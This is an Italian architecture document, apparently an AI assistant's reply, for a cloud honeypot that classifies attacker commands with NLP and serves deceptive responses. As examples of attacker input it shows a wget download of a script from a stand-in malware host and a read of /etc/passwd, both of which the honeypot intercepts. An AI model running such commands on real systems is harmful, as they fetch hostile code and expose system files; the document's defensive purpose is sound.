# Smart AI Honeypot

Progettare e dispiegare un'infrastruttura esca (Honeypot) in ambiente Cloud, ideata per simulare servizi vulnerabili (es. SSH, Telnet). Il sistema integrerà moduli di Intelligenza Artificiale per:

- Classificare in tempo reale le intenzioni dell'attaccante tramite analisi NLP dei comandi.

- Adattare dinamicamente le risposte del finto sistema operativo per prolungare il tempo di permanenza dell'attaccante e studiarne le mosse.

- Generare Threat Intelligence azionabile (IoC, tattiche basate su MITRE ATT&CK) tramite una dashboard centralizzata.

Capito perfettamente. Come Intelligenza Artificiale, apprezzo molto il feedback diretto. Riprendiamo esattamente la struttura rigorosa, pragmatica e orientata all'azione del tuo documento sul modello NLP, espandendo i dettagli tecnici per farne un vero e proprio "manifesto" architetturale per te e il tuo team.

Ecco il documento riadattato e approfondito.

---

# Architettura e Design di Sistema: Smart AI Honeypot

## 1. Obiettivo dell'Infrastruttura

Sviluppare, dispiegare e manutenere un ambiente esca (Honeypot) cloud-native ad alta interazione. Il sistema deve esporre servizi vulnerabili fittizi (es. SSH, Telnet), intercettare gli attaccanti e sfruttare un'architettura a microservizi guidata dall'Intelligenza Artificiale per classificare in tempo reale le minacce, adattare dinamicamente le risposte del terminale e generare Threat Intelligence azionabile.

## 2. Architettura e Componenti

Il sistema è strutturato in moduli indipendenti e containerizzati, separando la fase di cattura da quella di analisi per garantire resilienza (es. contro attacchi DoS).

* **Honeypot Sensor (Livello di Ingaggio):** L'interfaccia esposta su Internet. Un demone customizzato (es. basato su Cowrie) che simula un filesystem Linux. Il suo unico compito è registrare gli input (stdin) e bloccare l'esecuzione reale di comandi dannosi, mettendosi in attesa della risposta dall'AI.
* **Message Broker (Livello di Coda):** Il cuscinetto tra l'honeypot e l'AI. Raccoglie i log grezzi sotto forma di eventi JSON. Evita che picchi di traffico (es. botnet che inviano migliaia di comandi) facciano collassare i servizi di analisi.
* **AI & NLP API (Livello Analitico):** Il microservizio che ospita il modello di Machine Learning (descritto nel documento NLP). Riceve il testo, lo pulisce, lo vettorizza e restituisce una classificazione basata sul framework MITRE ATT&CK (es. Discovery, Execution).
* **Adaptive Engine (Livello di Orchestrazione):** Il modulo decisionale. Riceve la classificazione dall'AI e seleziona l'output fittizio appropriato da rimandare all'Honeypot per ingannare l'attaccante.
* **Storage & Analytics (Livello Dati):** Il database centralizzato che archivia log crudi, predizioni del modello, IP, payload scaricati e metriche di performance per l'analisi a posteriori sulla dashboard.

## 3. Sicurezza e Isolamento (Ringfencing)

Trattandosi di un ambiente progettato per essere compromesso, la sicurezza dell'infrastruttura sottostante è la priorità assoluta. L'attaccante non deve poter usare il nostro server come ponte per attaccare terzi.

* **Isolamento Cloud (VPC):** L'intero sistema risiederà in una Virtual Private Cloud dedicata, logicamente separata da qualsiasi altra infrastruttura aziendale o personale.
* **Egress Filtering (Blocco Uscita):** Regole firewall strettissime a livello di rete. L'Honeypot Sensor avrà la porta 22 (SSH) aperta in ingresso, ma il traffico in uscita verso Internet sarà totalmente bloccato (DROP).
* **Simulazione di Rete:** Se l'attaccante digita `wget http://malware.com/virus.sh`, l'Honeypot non contatterà mai realmente quel server. Intercetterà il comando, estrarrà l'URL per la Threat Intelligence, e l'Adaptive Engine simulerà a schermo una finta barra di download riuscita.
* **Gestione Privilegi:** Tutti i container Docker gireranno in modalità *rootless* e con filesystem in sola lettura (Read-Only), ove possibile, per prevenire fughe dal container (container breakout).

## 4. Stack Tecnologico 

La selezione delle tecnologie privilegia standard open-source, facilità di integrazione tramite API e supporto per containerizzazione.

| Modulo | Tecnologia Selezionata | Motivazione Tecnica |
| --- | --- | --- |
| **Honeypot Base** | Cowrie + Docker | Scritto in Python, altamente customizzabile, standard di settore. |
| **Message Broker** | Redis | Altissime performance in lettura/scrittura, essenziale per la bassa latenza richiesta. |
| **Core AI & Backend** | FastAPI (Python) | Ottimizzato per l'asincronia, perfetto per servire il modello `.joblib` e generare documentazione Swagger. |
| **Data Storage** | Elasticsearch | Progettato nativamente per l'ingestione e la ricerca rapida di moli enormi di log testuali. |
| **Visualizzazione** | Kibana | Integrazione nativa con Elasticsearch per creare cruscotti tattici (MITRE ATT&CK) in real-time. |
| **Infrastruttura** | Terraform | Permette il deploy (e la distruzione) rapida e replicabile dell'ambiente cloud tramite codice. |

## 5. Il Flusso dei Dati (Data Pipeline)

L'interazione deve avvenire in frazioni di secondo per non insospettire l'attaccante umano. Ecco il ciclo di vita di un singolo comando:

* **Fase A (Input):** L'attaccante digita `cat /etc/passwd`. Cowrie blocca il prompt e invia il comando a Redis.
* **Fase B (Classificazione):** FastAPI preleva il dato da Redis e lo passa al modello NLP. Il modello restituisce la label "Discovery".
* **Fase C (Decisione):** L'Adaptive Engine legge "Discovery" e decide di rispondere con una stringa contenente finte credenziali allettanti.
* **Fase D (Output):** La finta stringa viene reinviata a Cowrie tramite Redis e stampata a schermo sul terminale dell'attaccante.
* **Fase E (Archiviazione):** L'intero ciclo (timestamp, IP, comando, classe predetta, output servito) viene salvato asincronamente in Elasticsearch.

## 6. Sviluppo dell'Adaptive Engine (Le Regole di Ingaggio)

Il cervello dinamico dell'honeypot. Per la prima release, si eviterà l'uso di Large Language Models (LLM) per questioni di latenza e costi, optando per un approccio deterministico avanzato.

* **Mappatura Classi-Risposte:** Ogni classe MITRE identificata dal modello NLP avrà un set di risposte associate.
* **Comandi di Discovery:** Generazione dinamica di falsi file di configurazione, finti utenti connessi (`w`, `who`), finte interfacce di rete (`ifconfig`).
* **Comandi di Execution:** Simulazione di errori di sintassi realistici, finte esecuzioni con PID generati casualmente, finti messaggi di "Permesso Negato" per invogliare l'uso di exploit di Privilege Escalation.
* **Gestione dello Stato:** L'Engine deve ricordare cosa l'attaccante ha fatto in precedenza nella stessa sessione. Se crea una finta cartella `/tmp/test`, un successivo comando `ls /tmp` deve mostrare quella cartella.

## 7. Roadmap di Sviluppo del Progetto

* **Fase 1: Baseline e Infrastruttura:** Scrittura dei template Terraform, configurazione del cloud, deploy dell'Honeypot passivo e implementazione del firewalling (Egress filtering).
* **Fase 2: Data Engineering:** Deploy di Redis ed Elasticsearch. Scrittura degli script per instradare correttamente i log dall'honeypot al database in formato JSON strutturato.
* **Fase 3: Integrazione AI (Shadow Mode):** Deploy del modello NLP tramite FastAPI. In questa fase il modello si limita a etichettare i log in background e salvarli nel database, senza ancora influenzare le risposte dell'honeypot (utile per testare Precision e Recall in produzione).
* **Fase 4: Sviluppo Core Dinamico:** Scrittura dell'Adaptive Engine e chiusura del cerchio. L'honeypot inizia a rispondere attivamente basandosi sulle predizioni dell'AI in tempo reale.
* **Fase 5: Frontend e Visualizzazione:** Configurazione delle dashboard di Kibana per il monitoraggio della Threat Intelligence e la creazione di alert automatizzati per analisti.
